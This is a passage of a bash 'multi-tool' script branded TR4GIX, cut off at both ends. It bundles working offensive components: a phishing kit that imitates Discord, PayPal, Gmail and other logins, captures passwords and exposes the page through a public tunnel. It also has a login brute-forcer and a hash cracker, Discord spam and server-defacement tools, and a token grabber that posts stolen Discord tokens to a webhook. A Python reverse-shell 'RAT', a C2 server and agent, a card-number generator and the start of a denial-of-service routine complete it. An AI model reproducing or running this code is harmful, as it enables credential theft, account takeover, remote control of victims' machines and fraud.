button{width:100%;padding:12px;background:$c;color:#fff;border:0;border-radius:7px;font-weight:600}</style></head>
<body><form class="c" method="POST" action="/"><h2>$b</h2><p>Sign in to continue</p>
<input name="username" placeholder="Email or username" required><input name="password" type="password" placeholder="Password" required>
<button>Sign in</button></form></body></html>
HTML
}
phish_start(){ panel "phishing page"
  echo -e "  ${M}1${D} Discord  ${M}2${D} Steam  ${M}3${D} Netflix  ${M}4${D} PayPal"
  echo -e "  ${M}5${D} Roblox   ${M}6${D} Twitter ${M}7${D} Gmail   ${M}8${D} Microsoft"
  echo -e "  ${M}9${D} Apple    ${M}10${D} TikTok  ${M}11${D} Generic"
  local t b c; read -rp "  ${C}▸${D} brand: " t
  case $t in 1)b=Discord;c=#5865F2;;2)b=Steam;c=#171a21;;3)b=Netflix;c=#e50914;;4)b=PayPal;c=#003087;;
   5)b=Roblox;c=#e2231a;;6)b=Twitter;c=#1d9bf0;;7)b=Gmail;c=#1a73e8;;8)b=Microsoft;c=#0067b8;;
   9)b=Apple;c=#000;;10)b=TikTok;c=#000;;11)b="Sign in";c=#1877f2;;*) return;; esac
  local dir="$PH/run"; mkdir -p "$dir"; phish_tpl "$b" "$c" "$dir/index.html"
  local port; port=$(ask "port [8080]"); port=${port:-8080}
  local redir; redir=$(ask "redirect [https://google.com]"); redir=${redir:-https://google.com}
  cat > "$PH/catch.py" <<'PY'
import http.server, socketserver, datetime, sys
P,DD,O,R=sys.argv[1],sys.argv[2],sys.argv[3],sys.argv[4]
class H(http.server.SimpleHTTPRequestHandler):
    def __init__(s,*a,**k): super().__init__(*a,directory=DD,**k)
    def do_POST(s):
        n=int(s.headers.get('Content-Length',0)); raw=s.rfile.read(n).decode('utf-8','ignore')
        open(O,'a').write(f"[{datetime.datetime.now():%F %T}] {s.client_address[0]} | {raw} | {s.headers.get('User-Agent','')[:50]}\n")
        s.send_response(302); s.send_header('Location',R); s.end_headers()
    def log_message(s,*a): pass
socketserver.TCPServer.allow_reuse_address=True
socketserver.TCPServer(("",int(P)),H).serve_forever()
PY
  PH_CREDS="$LG/creds_${b}_$(date +%s).txt"
  $PY "$PH/catch.py" "$port" "$dir" "$PH_CREDS" "$redir" >/dev/null 2>&1 & PH_PID=$!
  ok "pid $PH_PID · http://127.0.0.1:$port"
  if have cloudflared; then
    cloudflared tunnel --url "http://127.0.0.1:$port" --no-autoupdate > "$LG/tunnel.log" 2>&1 & PH_TUN=$!
    sleep 8; local url; url=$(grep -oE 'https://[a-z0-9-]+\.trycloudflare\.com' "$LG/tunnel.log" | head -1)
    [ -n "$url" ] && ok "${G}PUBLIC $url${D}" || warn "tunnel failed"
  else warn "cloudflared missing"; fi
  info "creds → $PH_CREDS"; pause; }
phish_stop(){ [ -n "$PH_PID" ] && kill "$PH_PID" 2>/dev/null; [ -n "$PH_TUN" ] && kill "$PH_TUN" 2>/dev/null; PH_PID=""; PH_TUN=""; ok stopped; }
phish_live(){ [ -z "$PH_CREDS" ] && { warn "no capture"; pause; return; }; tail -f "$PH_CREDS"; }
menu_phish(){ while :; do panel phishing; item 1 "start + tunnel"; item 2 "live creds"; item 3 stop; item 4 "view all"; back
  prompt; read -r c; case $c in 1)phish_start;;2)phish_live;;3)phish_stop; pause;;4)cat "$LG"/creds_*.txt 2>/dev/null | tail -40; pause;;0)break;;esac; done; }

# ================= BRUTE =================
bf_auto(){ panel "auto brute"; local u; u=$(ask url); [ -z "$u" ] && return
  local h; h=$(printf '%s' "$u" | awk -F/ '{print $3}' | sed 's/:.*//'); dz_init "$h"
  local wl="$DZ/wordlist.txt" n=${h%%.*}
  { for y in 2024 2025 2026 123 1234 '!' '@'; do echo "${n}${y}"; echo "${y}${n}"; done; echo "$n"; cat "$WL/rockyou_mini.txt"; } | sort -u > "$wl"
  local f; f=$(CURL -sL -A "$(ua)" "$u" | $PY -c '
import sys,re
h=sys.stdin.read()
for f in re.findall(r"<form[\s\S]*?</form>",h,re.I):
    if re.search(r"type=[\"\x27]?password",f,re.I):
        a=re.search(r"action=[\"\x27]([^\"\x27]*)",f,re.I)
        p=re.search(r"<input[^>]*type=[\"\x27]?password[^>]*name=[\"\x27]([^\"\x27]+)",f,re.I)
        x=re.search(r"<input[^>]*name=[\"\x27]([^\"\x27]+)[^>]*type=[\"\x27]?(text|email)",f,re.I)
        if p and x: print((a.group(1) if a else ""),"|",x.group(1),"|",p.group(1));break')
  [ -z "$f" ] && { warn "no form"; pause; return; }
  local a uf pf; a=$(printf '%s' "$f"|cut -d'|' -f1|tr -d ' '); uf=$(printf '%s' "$f"|cut -d'|' -f2|tr -d ' '); pf=$(printf '%s' "$f"|cut -d'|' -f3|tr -d ' ')
  [ -z "$a" ] && a="$u"; case "$a" in http*) ;; *) a="$(printf '%s' "$u"|sed -E 's#(https?://[^/]+).*#\1#')$a";; esac
  ok "form $a"; local us; us=$(ask "username (blank = admin/root)")
  $PY - "$a" "$uf" "$pf" "$us" "$wl" "$THREADS" "$BUDGET" "$HITS" "$DZ/hits.txt" <<'PY'
import sys, threading, requests, random, string
from concurrent.futures import ThreadPoolExecutor
a,uf,pf,us,wl,th,bud,cap,out=sys.argv[1:10]; th,bud,cap=int(th),int(bud),int(cap)
users=[x.strip() for x in us.split(',') if x.strip()] or ["admin","root"]
pws=[l.rstrip('\n') for l in open(wl,errors='ignore') if l.strip()]
lk=threading.Lock(); lo=threading.local(); stop=threading.Event(); hits=[]; c=[0]
def S():
    if not hasattr(lo,"s"): lo.s=requests.Session()
    return lo.s
rnd="".join(random.choices(string.ascii_lowercase,k=10))
b=S().post(a,data={uf:rnd,pf:rnd},timeout=10); bl,bs=len(b.content),b.status_code
def one(j):
    u,p=j
    if stop.is_set(): return
    with lk:
        c[0]+=1
        if c[0]>bud: stop.set(); return
    try:
        r=S().post(a,data={uf:u,pf:p},timeout=10)
        if r.status_code!=bs or abs(len(r.content)-bl)>max(60,bl*0.1):
            with lk:
                hits.append(f"{u}:{p}"); print(f"\n  \033[1;32m[+]\033[0m {u}:{p}"); open(out,"a").write(f"{u}:{p}\n")
                if len(hits)>=cap: stop.set()
        else: print(f"\r  [-] {c[0]}/{bud}",end="",flush=True)
    except Exception: pass
try:
    with ThreadPoolExecutor(max_workers=th) as ex: list(ex.map(one,[(u,p) for u in users for p in pws]))
except KeyboardInterrupt: stop.set()
print(f"\n\n  {c[0]} requests · {len(hits)} hit(s)")
PY
  pause; }
bf_hash(){ panel "hash crack"; local h wl; h=$(ask hash); wl=$(ask wordlist); [ -f "$wl" ] || { pause; return; }
  $PY - "$h" "$wl" <<'PY'
import hashlib,sys
h,wl=sys.argv[1].lower(),sys.argv[2]
a={32:hashlib.md5,40:hashlib.sha1,64:hashlib.sha256,128:hashlib.sha512}.get(len(h))
if not a: print("unknown"); sys.exit()
for w in open(wl,errors='ignore'):
    w=w.rstrip('\n')
    if a(w.encode()).hexdigest()==h: print(f"[+] {w}"); break
else: print("[-] not found")
PY
  pause; }
bf_ident(){ panel "hash id"; local h; h=$(ask hash); local n=${#h}
  case "$h" in \$2*\$*) ok bcrypt;; \$argon2*) ok argon2;; \$6\$*) ok sha512crypt;; \$5\$*) ok sha256crypt;;
   \$1\$*) ok md5crypt;; *) case $n in 32)ok MD5/NTLM;;40)ok SHA1;;64)ok SHA256;;128)ok SHA512;;*)warn unknown;;esac;; esac; pause; }
menu_brute(){ while :; do panel brute; item 1 "auto form"; item 2 "hash crack"; item 3 "hash id"; back
  prompt; read -r c; case $c in 1)bf_auto;;2)bf_hash;;3)bf_ident;;0)break;;esac; done; }

# ================= WEB =================
w_tech(){ panel "tech detect"; local u; u=$(ask url); [ -z "$u" ] && return
  CURL -sI -A "$(ua)" "$u" | grep -iE 'server|x-powered-by|via|x-generator|cf-ray' | sed 's/^/  /'
  CURL -s -A "$(ua)" "$u" | grep -oiE 'wp-content|drupal|joomla|shopify|react|vue|angular|laravel|django|next\.js' | sort -u | sed 's/^/  body: /'; pause; }
w_resp(){ panel response; local u; u=$(ask url); [ -z "$u" ] && return
  CURL -s -o /dev/null -w "  %{http_code} · %{time_total}s · %{size_download}b\n" -L "$u"; pause; }
w_jwt(){ panel jwt; local t; t=$(ask token); $PY - "$t" <<'PY'
import sys, json, base64, datetime
t=sys.argv[1].split(".")
def d(p):
    p+="="*(-len(p)%4); return json.loads(base64.urlsafe_b64decode(p))
try:
    print("  header :", json.dumps(d(t[0])))
    pl=d(t[1]); print("  payload:", json.dumps(pl,indent=2))
    if "exp" in pl: print("  expires:", datetime.datetime.utcfromtimestamp(pl["exp"]))
except Exception as e: print("  bad:", e)
PY
  pause; }
w_cms(){ panel "cms audit"; local u; u=$(ask url); u=${u%/}; [ -z "$u" ] && return
  for p in readme.html license.txt wp-json/wp/v2/users xmlrpc.php wp-login.php CHANGELOG.txt; do
    c=$(CURL -s -o /dev/null -w '%{http_code}' "$u/$p"); [ "$c" = 200 ] && ok "$u/$p"; throttle; done
  CURL -s "$u/wp-json/wp/v2/users" | jq -r '.[]? | "  user \(.name)"' 2>/dev/null; pause; }
w_methods(){ panel "http methods"; local u; u=$(ask url); [ -z "$u" ] && return
  for m in GET OPTIONS PUT DELETE TRACE PATCH; do
    c=$(CURL -s -o /dev/null -w '%{http_code}' -X "$m" "$u"); case $c in 200|201|204) ok "$m ($c)";; 405) info "$m blocked";; *) warn "$m $c";; esac; done; pause; }
w_cors(){ panel "cors check"; local u; u=$(ask url); [ -z "$u" ] && return
  local h; h=$(CURL -s -o /dev/null -D - -H "Origin: https://evil.tr4gix.com" "$u")
  echo "$h" | grep -i 'access-control' | sed 's/^/  /' || info "no CORS headers"
  echo "$h" | grep -qi 'allow-origin: \*' && bad wildcard; pause; }
w_redirect(){ panel "open redirect"; local u; u=$(ask url); [ -z "$u" ] && return
  for p in url redirect next return to dest; do
    CURL -s -o /dev/null -D - "$u" -G --data-urlencode "$p=https://evil.tr4gix.com" | grep -i '^location:' | grep -q 'evil.tr4gix' && ok "$p redirects"
  done; pause; }
w_backup(){ panel "backup brute"; local u; u=$(ask url); [ -z "$u" ] && return
  for s in .bak .old .backup .orig .save .swp '~' .zip .tar.gz .txt; do
    c=$(CURL -s -o /dev/null -w '%{http_code}' "$u$s"); [ "$c" = 200 ] && ok "$u$s"; throttle; done; pause; }
w_dir(){ panel "dir brute"; local u wl; u=$(ask url); wl=$(ask "wordlist [$WL/adpaths.txt]"); wl=${wl:-$WL/adpaths.txt}
  while read -r d; do [ -z "$d" ] && continue; throttle
    c=$(CURL -s -o /dev/null -w '%{http_code}' "$u/$d"); case $c in 200|301|302|403) ok "[$c] $u/$d";; esac
  done < "$wl"; pause; }
menu_web(){ while :; do panel web; cat <<EOF
$(item 1 "tech detect")     $(item 5 "dir brute")
$(item 2 "response")        $(item 6 "http methods")
$(item 3 "cms audit")       $(item 7 "cors check")
$(item 4 "jwt analyzer")    $(item 8 "open redirect")
$(item 9 "backup brute")
EOF
back; prompt; read -r c
case $c in 1)w_tech;;2)w_resp;;3)w_cms;;4)w_jwt;;5)w_dir;;6)w_methods;;7)w_cors;;8)w_redirect;;9)w_backup;;0)break;;esac; done; }

# ================= DISCORD =================
DAPI="https://discord.com/api/v9"
d_tokinfo(){ panel "token info"; local t; t=$(ask token)
  CURL -s -H "Authorization: $t" "$DAPI/users/@me" | jq -r '"  \(.username)#\(.discriminator) · \(.id)\n  \(.email) · 2fa:\(.mfa_enabled) · nitro:\(.premium_type)"' 2>/dev/null; pause; }
d_bulk(){ panel "bulk token check"; local f; f=$(ask "token file"); [ -f "$f" ] || { pause; return; }
  local o="$LOOT/tokens_valid_$(date +%s).txt"
  while read -r t; do [ -z "$t" ] && continue
    r=$(CURL -s -H "Authorization: $t" "$DAPI/users/@me")
    echo "$r" | jq -e '.username' >/dev/null 2>&1 && echo "$t | $(echo "$r"|jq -r '.username')#$(echo "$r"|jq -r '.discriminator')" | tee -a "$o"
  done < "$f"; ok "$(wc -l < "$o" 2>/dev/null || echo 0) valid"; pause; }
d_webhook(){ panel "webhook info"; local w; w=$(ask url); CURL -s "$w" | jq -r '"  \(.name) · ch \(.channel_id)"' 2>/dev/null; pause; }
d_webspam(){ panel "webhook spam"; local w; w=$(ask url); local m; m=$(ask "msg [@everyone]"); m=${m:-@everyone}
  local n; n=$(ask "count [20]"); n=${n:-20}; local i
  for i in $(seq 1 "$n"); do CURL -s -o /dev/null -H "Content-Type: application/json" -d "{\"content\":\"$m\"}" "$w"; printf "\r  %s/%s" "$i" "$n"; sleep 0.4; done; echo; ok done; pause; }
d_invite(){ panel invite; local c; c=$(ask code)
  CURL -s "$DAPI/invites/$c?with_counts=true" | jq -r '"  \(.guild.name) · \(.approximate_member_count) members"' 2>/dev/null; pause; }
d_massdm(){ panel "mass dm"; local t; t=$(ask token); local m; m=$(ask message)
  local g; g=$(CURL -s -H "Authorization: $t" "$DAPI/users/@me/guilds" | jq -r '.[0].id')
  [ -z "$g" ] && { bad "no guild"; pause; return; }
  for id in $(CURL -s -H "Authorization: $t" "$DAPI/guilds/$g/members?limit=20" | jq -r '.[].user.id'); do
    ch=$(CURL -s -X POST -H "Authorization: $t" -H "Content-Type: application/json" -d "{\"recipients\":[\"$id\"]}" "$DAPI/users/@me/channels" | jq -r '.id')
    [ "$ch" != null ] && CURL -s -o /dev/null -X POST -H "Authorization: $t" -H "Content-Type: application/json" -d "{\"content\":\"$m\"}" "$DAPI/channels/$ch/messages"
    printf "\r  %s" "$id"; sleep 1; done; echo; pause; }
d_disabler(){ panel "account disabler"; local t; t=$(ask token)
  CURL -s -o /dev/null -X PATCH -H "Authorization: $t" -H "Content-Type: application/json" -d '{"status":"invisible"}' "$DAPI/users/@me/settings"
  ok invisible; pause; }
d_cleardm(){ panel "clear DMs"; local t; t=$(ask token)
  for id in $(CURL -s -H "Authorization: $t" "$DAPI/users/@me/channels" | jq -r '.[] | select(.type==1) | .id'); do
    CURL -s -o /dev/null -X DELETE -H "Authorization: $t" "$DAPI/channels/$id"; printf "\r  %s" "$id"; done; echo; ok closed; pause; }
d_nuke(){ panel "soft nuke"; local t; t=$(ask token)
  for g in $(CURL -s -H "Authorization: $t" "$DAPI/users/@me/guilds" | jq -r '.[].id' | head -5); do
    CURL -s -o /dev/null -X PATCH -H "Authorization: $t" -H "Content-Type: application/json" -d '{"name":"nuked by TR4GIX"}' "$DAPI/guilds/$g"
    CURL -s -o /dev/null -X POST -H "Authorization: $t" -H "Content-Type: application/json" -d '{"name":"tr4gix","type":0}' "$DAPI/guilds/$g/channels"
    printf "\r  %s" "$g"; sleep 1; done; echo; ok done; pause; }
d_group(){ panel "group spammer"; local t; t=$(ask token); local m; m=$(ask message)
  local ids; ids=$(ask "user ids (comma)"); local j; j=$(echo "$ids" | sed 's/,/","/g')
  ch=$(CURL -s -X POST -H "Authorization: $t" -H "Content-Type: application/json" -d "{\"recipients\":[\"$j\"]}" "$DAPI/users/@me/channels" | jq -r '.id')
  [ "$ch" = null ] && { bad "create failed"; pause; return; }
  for i in $(seq 1 10); do CURL -s -o /dev/null -X POST -H "Authorization: $t" -H "Content-Type: application/json" -d "{\"content\":\"$m\"}" "$DAPI/channels/$ch/messages"; sleep 1; done; ok "10 sent"; pause; }
d_nitro(){ panel "nitro gen"; local n; n=$(ask "count [10]"); n=${n:-10}; local i
  for i in $(seq 1 "$n"); do echo "https://discord.gift/$(tr -dc 'A-Za-z0-9' < /dev/urandom | head -c 16)"; done | tee "$LOOT/nitro_$(date +%s).txt"; pause; }
d_grabber(){ panel "token grabber"; local w; w=$(cat "$HOOK"); [ -n "$w" ] && info "hook saved"
  local v; v=$(ask "webhook (blank = keep)"); [ -n "$v" ] && { w=$v; printf '%s' "$w" > "$HOOK"; }
  local o="$LOOT/grabber_$(date +%s).py"
  cat > "$o" <<PY
import os, re, json, glob, urllib.request
WH = "$w"
def find():
    out = []
    for base in [os.path.expandvars(r"%LOCALAPPDATA%\\\\Discord"), os.path.expanduser("~/.config/discord")]:
        for f in glob.glob(base + "/**/leveldb/*.ldb", recursive=True) + glob.glob(base + "/**/leveldb/*.log", recursive=True):
            try:
                d = open(f, "rb").read().decode("utf-8", "ignore")
                out += re.findall(r"[\w-]{24,28}\.[\w-]{6}\.[\w-]{27,38}", d)
            except Exception: pass
    return sorted(set(out))
t = find(); print("\n".join(t) or "none found")
if WH and t:
    body = json.dumps({"content": "**TR4GIX grabber** \`\`\`\n" + "\n".join(t) + "\n\`\`\`"})
    urllib.request.urlopen(urllib.request.Request(WH, body.encode(), {"Content-Type": "application/json"}))
    print("posted")
PY
  ok "$o"; local a; a=$(ask "run now? y/N"); [ "$a" = y ] && $PY "$o"; pause; }
menu_discord(){ while :; do panel discord; cat <<EOF
$(item 1 "token info")       $(item 6 "invite lookup")
$(item 2 "bulk token check") $(item 7 "mass DM")
$(item 3 "webhook info")     $(item 8 "account disabler")
$(item 4 "webhook spam")     $(item 9 "clear DMs")
$(item 5 "token nuke")       $(item 10 "group spammer")
$(item 11 "nitro gen")       $(item 12 "token grabber")
EOF
back; prompt; read -r c
case $c in 1)d_tokinfo;;2)d_bulk;;3)d_webhook;;4)d_webspam;;5)d_nuke;;6)d_invite;;7)d_massdm;;
 8)d_disabler;;9)d_cleardm;;10)d_group;;11)d_nitro;;12)d_grabber;;0)break;;esac; done; }

# ================= GENERATORS =================
g_cc(){ panel "cc gen"; local b; b=$(ask "BIN [4]"); b=${b:-4}; local n; n=$(ask "count [5]"); n=${n:-5}
  $PY - "$b" "$n" <<'PY'
import sys, random
b,n=sys.argv[1],int(sys.argv[2])
for _ in range(n):
    d=[int(c) for c in b]+[random.randint(0,9) for _ in range(15-len(b))]
    for i in range(len(d)-1,-1,-1):
        if (len(d)-i)%2==0:
            d[i]*=2
            if d[i]>9: d[i]-=9
    print("  "+"".join(map(str,d))+"%d"%((-sum(d))%10))
PY
  pause; }
g_gift(){ panel "giftcard gen"; local n; n=$(ask "count [5]"); n=${n:-5}; local i
  for i in $(seq 1 "$n"); do echo "  $(tr -dc 'A-Z0-9' < /dev/urandom | head -c 4)-$(tr -dc 'A-Z0-9' < /dev/urandom | head -c 4)-$(tr -dc 'A-Z0-9' < /dev/urandom | head -c 4)-$(tr -dc 'A-Z0-9' < /dev/urandom | head -c 4)"; done; pause; }
g_wallet(){ panel "wallet gen"; $PY - <<'PY'
import random
b="123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz"
print("  BTC:", "1"+"".join(random.choices(b,k=33)))
print("  ETH: 0x"+"".join(random.choices("0123456789abcdef",k=40)))
PY
  pause; }
g_ascii(){ panel "ascii art"; local w; w=$(ask text); $PY - "$w" <<'PY'
import sys
F={'A':"█▀█\n█▀█\n▀ ▀",'B':"█▀▄\n█▀▄\n▀ ▀",'C':"█▀▀\n█  \n▀▀▀",'D':"█▀▄\n█ █\n▀▀ ",
'E':"█▀▀\n█▀▀\n▀▀▀",'F':"█▀▀\n█▀▀\n▀  ",'G':"█▀▀\n█ █\n▀▀▀",'H':"█ █\n█▀█\n▀ ▀",'I':"█\n█\n▀",
'J':"  █\n  █\n▀▀ ",'K':"█ █\n█▀▄\n▀ ▀",'L':"█  \n█  \n▀▀▀",'M':"█▄█\n█ █\n▀ ▀",'N':"█▄ █\n█ ▀█\n▀  ▀",
'O':"█▀█\n█ █\n▀▀▀",'P':"█▀█\n█▀▀\n▀  ",'Q':"█▀█\n█ █\n▀▀█",'R':"█▀█\n█▀▄\n▀ ▀",'S':"█▀▀\n▀▀█\n▀▀▀",
'T':"▀█▀\n █ \n ▀ ",'U':"█ █\n█ █\n▀▀▀",'V':"█ █\n█ █\n ▀ ",'W':"█ █\n█▄█\n▀ ▀",'X':"█ █\n ▀ \n█ █",
'Y':"█ █\n ▀ \n ▀ ",'Z':"▀▀█\n ▀█\n▀▀▀"}
w=sys.argv[1].upper(); r=["","",""]
for ch in w:
    if ch in F:
        for i,l in enumerate(F[ch].split("\n")): r[i]+=l+" "
    else:
        for i in range(3): r[i]+="  "
print("\n".join("  "+x for x in r))
PY
  pause; }
g_img2ascii(){ panel "image → ascii"; local f; f=$(ask image); [ -f "$f" ] || { pause; return; }
  $PY -c "import PIL" 2>/dev/null || $PY -m pip install pillow -q
  $PY - "$f" <<'PY'
import sys
from PIL import Image
im=Image.open(sys.argv[1]).convert("L"); w=100; h=int(im.height/im.width*w*0.45)
im=im.resize((w,h)); ch=" .:-=+*#%@"
for y in range(h): print("".join(ch[min(len(ch)-1,im.getpixel((x,y))*len(ch)//256)] for x in range(w)))
PY
  pause; }
g_txt2img(){ panel "text → image"; local t; t=$(ask text); local o="$LOOT/text_$(date +%s).png"
  $PY -c "import PIL" 2>/dev/null || $PY -m pip install pillow -q
  $PY - "$t" "$o" <<'PY'
import sys
from PIL import Image, ImageDraw
im=Image.new("RGB",(900,120),"#0d1117"); ImageDraw.Draw(im).text((24,44),sys.argv[1],fill="#ff2e88")
im.save(sys.argv[2]); print("  "+sys.argv[2])
PY
  pause; }
g_rat(){ panel "python rat"; local ip port; ip=$(ask LHOST); port=$(ask "LPORT [4444]"); port=${port:-4444}
  local o="$LOOT/rat_$(date +%s).py"
  printf 'import socket, subprocess, os\ns=socket.socket(); s.connect(("%s", %s))\nos.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2)\nsubprocess.call(["/bin/sh","-i"])\n' "$ip" "$port" > "$o"
  ok "$o"; pause; }
g_c2(){ panel "c2 pair"; local ip port; ip=$(ask LHOST); port=$(ask "LPORT [9001]"); port=${port:-9001}
  local s="$LOOT/c2_server_$(date +%s).py" a="$LOOT/c2_agent_$(date +%s).py"
  cat > "$s" <<PY
import socket
s=socket.socket(); s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1)
s.bind(("0.0.0.0",$port)); s.listen(1); print("listening $port")
c,addr=s.accept(); print("from",addr)
while True:
    cmd=input("c2> "); c.send(cmd.encode()); print(c.recv(8192).decode("utf-8","ignore"))
PY
  cat > "$a" <<PY
import socket, subprocess
while True:
    try:
        s=socket.socket(); s.connect(("$ip",$port))
        while True:
            c=s.recv(4096).decode()
            if not c: break
            s.send(subprocess.getoutput(c).encode())
    except Exception: pass
PY
  ok "$s"; ok "$a"; pause; }
g_exe2py(){ panel "exe → py"; local f; f=$(ask exe); [ -f "$f" ] || { pause; return; }
  $PY -m pip install pyinstxtractor -q 2>/dev/null
  $PY -c "import pyinstxtractor;pyinstxtractor.main('$f')" 2>/dev/null || warn "python -m pyinstxtractor '$f'"; pause; }
g_compress(){ panel compress; local f; f=$(ask file); [ -f "$f" ] || { pause; return; }
  gzip -c "$f" | base64 -w0 > "$f.b64.gz"; ok "$f.b64.gz"; pause; }
g_protect(){ panel "protect script"; local f; f=$(ask "python file"); [ -f "$f" ] || { pause; return; }
  $PY - "$f" "${f%.py}_prot.py" <<'PY'
import sys, marshal, base64, zlib
c=compile(open(sys.argv[1]).read(), sys.argv[1], "exec")
b=base64.b64encode(zlib.compress(marshal.dumps(c))).decode()
open(sys.argv[2],"w").write("import marshal,zlib,base64\nexec(marshal.loads(zlib.decompress(base64.b64decode('%s'))))\n"%b)
PY
  ok "${f%.py}_prot.py"; pause; }
menu_gen(){ while :; do panel generators; cat <<EOF
$(item 1 "credit card gen")  $(item 7 "text → image")
$(item 2 "giftcard gen")     $(item 8 "python RAT")
$(item 3 "wallet gen")       $(item 9 "C2 pair")
$(item 4 "ascii art")        $(item 10 "exe → py")
$(item 5 "image → ascii")    $(item 11 "compress file")
$(item 6 "protect script")
EOF
back; prompt; read -r c
case $c in 1)g_cc;;2)g_gift;;3)g_wallet;;4)g_ascii;;5)g_img2ascii;;6)g_protect;;7)g_txt2img;;
 8)g_rat;;9)g_c2;;10)g_exe2py;;11)g_compress;;0)break;;esac; done; }

# ================= UTILS =================
u_cipher(){ panel cipher; local s; s=$(ask text)
  echo -e "  rot13  $(printf '%s' "$s" | tr 'A-Za-z' 'N-ZA-Mn-za-m')"
  echo -e "  atbash $(printf '%s' "$s" | tr 'A-Za-z' 'ZYXWVUTSRQPONMLKJIHGFEDCBAzyxwvutsrqponmlkjihgfedcba')"
  echo -e "  b64    $(printf '%s' "$s" | base64 -w0)"; pause; }
u_pass(){ panel "password gen"; local l; l=$(ask "length [20]"); l=${l:-20}
  echo -e "\n  ${W}$(tr -dc 'A-Za-z0-9!@#$%^&*' < /dev/urandom | head -c "$l")${D}"; pause; }
u_selfsec(){ panel "self security"; local p; read -rsp "  ${C}▸${D} password: " p; echo
  [ ${#p} -lt 8 ] && bad short || ok "${#p} chars"
  local s; s=$(printf '%s' "$p" | sha1sum | cut -d' ' -f1)
  local r; r=$(CURL -s "https://api.pwnedpasswords.com/range/${s:0:5}" | grep -i "^${s:5}" | cut -d: -f2)
  [ -n "$r" ] && bad "pwned $r×" || ok clean; pause; }
u_pcinfo(){ panel "pc info"; uname -a 2>/dev/null; echo "public: $(CURL -s ifconfig.me)"; pause; }
u_rainbow(){ panel rainbow; local wl; wl=$(ask "wordlist [$WL/rockyou_mini.txt]"); wl=${wl:-$WL/rockyou_mini.txt}
  local o="$LOOT/rainbow_$(date +%s).txt"; while read -r w; do echo "$(printf '%s' "$w" | md5sum | cut -d' ' -f1):$w"; done < "$wl" > "$o"
  ok "$(wc -l < "$o") → $o"; pause; }
u_wl(){ panel "wordlist merge"; local f; f=$(ask file); [ -f "$f" ] || { pause; return; }
  cat "$f" >> "$WL/merged.txt"; sort -u "$WL/merged.txt" -o "$WL/merged.txt"; ok "$(wc -l < "$WL/merged.txt") unique"; pause; }
u_vpn(){ panel "free proxy fetch"
  CURL -s "https://api.proxyscrape.com/v2/?request=getproxies&protocol=http&timeout=5000" | head -30 | sed 's/^/  /'
  local a; a=$(ask "save? y/N"); [ "$a" = y ] && CURL -s "https://api.proxyscrape.com/v2/?request=getproxies&protocol=http&timeout=5000" | sed 's#^#http://#' >> "$PROXY_LIST"
  pause; }
u_ytdl(){ panel "youtube dl"; need yt-dlp || { pause; return; }; yt-dlp -P "$LOOT" "$(ask url)"; pause; }
u_backup(){ panel "backup / restore"; item 1 backup; item 2 restore; back; local c; read -rp "  ${C}▸${D} " c
  [ "$c" = 1 ] && { tar czf "$LOOT/backup_$(date +%s).tar.gz" -C "$HOME" tr4gix-mt 2>/dev/null; ok "in loot"; }
  [ "$c" = 2 ] && { local f; f=$(ask tar); [ -f "$f" ] && tar xzf "$f" -C "$HOME" && ok restored; }; pause; }
menu_utils(){ while :; do panel utils; cat <<EOF
$(item 1 "cipher")        $(item 5 "rainbow table")
$(item 2 "password gen")  $(item 6 "wordlist merge")
$(item 3 "self security") $(item 7 "free proxy fetch")
$(item 4 "pc info")       $(item 8 "youtube dl")
$(item 9 "backup/restore")
EOF
back; prompt; read -r c
case $c in 1)u_cipher;;2)u_pass;;3)u_selfsec;;4)u_pcinfo;;5)u_rainbow;;6)u_wl;;7)u_vpn;;8)u_ytdl;;9)u_backup;;0)break;;esac; done; }

c_enc(){ panel "encrypt file"; local f; f=$(ask file); [ -f "$f" ] || { pause; return; }
  local p; read -rsp "  ${C}▸${D} password: " p; echo; [ -z "$p" ] && return
  local t; t=$(tmpfile); local h; h=$(sha256sum "$f" | cut -d' ' -f1)
  { echo "TR4GIXv1"; echo "SHA256:$h"; cat "$f"; } > "$t"
  printf '%s' "$p" | openssl enc -aes-256-cbc -pbkdf2 -iter 300000 -salt -in "$t" -out "$f.enc" -pass stdin
  [ -s "$f.enc" ] && ok "$f.enc"; pause; }
c_dec(){ panel "decrypt file"; local f; f=$(ask ".enc"); [ -f "$f" ] || { pause; return; }
  local p; read -rsp "  ${C}▸${D} password: " p; echo; local t; t=$(tmpfile)
  printf '%s' "$p" | openssl enc -d -aes-256-cbc -pbkdf2 -iter 300000 -in "$f" -out "$t" -pass stdin 2>/dev/null
  [ "$(head -1 "$t" 2>/dev/null)" = "TR4GIXv1" ] || { bad "wrong password"; pause; return; }
  local want; want=$(sed -n '2p' "$t" | cut -d: -f2); local o="${f%.enc}"; tail -n +3 "$t" > "$o"
  [ "$want" = "$(sha256sum "$o" | cut -d' ' -f1)" ] && ok "$o verified" || { bad corrupt; rm -f "$o"; }; pause; }
menu_crypto(){ while :; do panel crypto; item 1 encrypt; item 2 decrypt; item 3 "seal dossier"; back
  prompt; read -r c; case $c in 1)c_enc;;2)c_dec;;3)dz_seal; pause;;0)break;;esac; done; }

# ================= NETWORK / DOS =================
n_sweep(){ panel sweep; local n; n=$(ask subnet); for i in $(seq 1 254); do (ping -c1 -W1 "$n.$i" >/dev/null 2>&1 && ok "$n.$i") & done; wait; pause; }
menu_net(){ while :; do panel network; item 1 "auto recon"; item 2 "quick scan"; item 3 "full tcp"; item 4 sweep; back
  prompt; read -r c
  case $c in 1)n_auto;; 2)t=$(ask target); need nmap && nmap -sT -T4 --top-ports 1000 "$t"; pause;;
   3)t=$(ask target); need nmap && nmap -sT -T4 -p- "$t"; pause;; 4)n_sweep;; 0)break;; esac; done; }

d_auto(){ panel "auto dos"; local t; t=$(ask target); [ -z "$t" ] && return
  local hp=0; case "$t" in http*) hp=1;; *:[0-9]*) hp=1;; esac
  if [ $hp -eq 0 ]; then warn "scanning common ports"; local host; host=$(printf '%s' "$t" | sed 's#.*//##; s#/.*##; s#:.*##')
    local found=""
    for p in 80 443 8080 8443 3000 5000 8000 8888 9000; do
      $PY -c "import socket,sys;s=socket.socket();s.settimeout(2);sys.exit(0 if s.connect_ex(('$host',$p))==0 else 1)" && found="$found $p"
    done
    [ -z "$found" ] && { bad "none open"; pause; return; }
    ok "open:$found"; t="http://$host$(echo $found | awk '{print ":"$1}')"; fi
  local r=no; is_root && r=root
  $PY - "$t" "$r" <<'PY'
import socket, ssl, sys, threading, time, random, os, signal, urllib.parse
